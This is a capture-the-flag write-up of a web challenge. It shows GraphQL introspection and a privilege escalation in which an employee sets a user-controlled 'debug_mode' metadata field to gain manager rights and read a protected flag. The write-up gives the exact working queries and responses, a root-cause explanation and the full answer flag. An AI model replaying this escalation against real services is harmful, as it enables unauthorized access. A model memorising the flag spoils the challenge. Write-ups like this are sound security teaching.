# Aetherion Dynamics

**Category:** Web  
**Challenge:** Aetherion Dynamics — Infrastructure Beyond Limits  
**Points:** 300  
**Flag:** `Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}`

## Reconnaissance

The target displayed a static landing page at `/`. The response identified the server as Werkzeug, but the page contained no useful links or forms.

Common API paths such as `/api`, `/login`, `/admin`, and `/docs` returned `404`. The GraphQL endpoint was available at:

```text
http://34.14.161.157:8083/graphql
```

A basic GraphQL request confirmed the endpoint:

```graphql
{
  __typename
}
```

The response was:

```json
{"data":{"__typename":"Query"}}
```

## Schema discovery

GraphQL introspection exposed the query and mutation names. The most interesting fields were:

- `companySecret` — read the flag, restricted to managers
- `updateMetadata(metadataJson: String!)`
- `promoteToManager`
- `debugSqlQuery(query: String!)`
- `adminPanelConfig(token: String)`
- `legacyLogin(username: String, password: String)`

The current session was an employee session:

```graphql
{
  me
}
```

Response:

```json
{
  "data": {
    "me": "User: guest_employee | Role: EMPLOYEE | Metadata: {\"theme\": \"light\", \"notifications\": true}"
  }
}
```

A direct query for the secret failed as expected:

```graphql
{
  companySecret
}
```

Response:

```json
{
  "errors": [
    {
      "message": "Access Denied: Managers Only."
    }
  ],
  "data": {
    "companySecret": null
  }
}
```

## Finding the privilege escalation

The `updateMetadata` mutation validated metadata keys, but it explicitly allowed a `debug_mode` key. The employee session could therefore enable debug mode:

```graphql
mutation {
  updateMetadata(metadataJson: "{\"debug_mode\":true}") {
    ok
  }
}
```

Response:

```json
{
  "data": {
    "updateMetadata": {
      "ok": true
    }
  }
}
```

The session metadata changed to:

```text
{"debug_mode":true}
```

The `promoteToManager` mutation normally rejected the employee with:

```text
Unauthorized: You must be a Manager or in Debug Mode.
```

After enabling `debug_mode`, the same mutation succeeded:

```graphql
mutation {
  promoteToManager {
    newRole
  }
}
```

Response:

```json
{
  "data": {
    "promoteToManager": {
      "newRole": "MANAGER"
    }
  }
}
```

The session now reported manager privileges:

```graphql
{
  me
}
```

Response:

```text
User: guest_employee | Role: MANAGER | Metadata: {"debug_mode":true}
```

## Retrieving the flag

The manager-only query then returned the flag:

```graphql
{
  companySecret
}
```

Response:

```json
{
  "data": {
    "companySecret": "Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"
  }
}
```

## Root cause

The application treated a user-controlled metadata setting as a trusted authorization signal. Any employee could set `debug_mode` to `true`, and the promotion resolver accepted that value as an alternative to manager authorization.

The debug-only behavior should have been controlled by server-side configuration or a separate privileged claim. User-editable metadata should never grant administrative privileges.

## Flag

```text
Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}
```
